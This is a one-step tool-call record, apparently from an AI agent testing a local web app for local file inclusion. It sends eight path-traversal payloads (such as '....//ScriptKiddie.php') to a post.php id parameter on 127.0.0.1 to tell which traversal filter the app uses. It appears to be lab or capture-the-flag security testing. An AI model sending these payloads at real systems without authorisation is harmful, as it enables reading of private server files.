# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":300,"max-requests":8,"regexp-match":"Script Kiddie|Post not found","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["....//ScriptKiddie.php","...//","..././","./../","..//",".././","../.",".../"]}},"identifier":"lfi_discriminate_basename_vs_strreplace"}
```

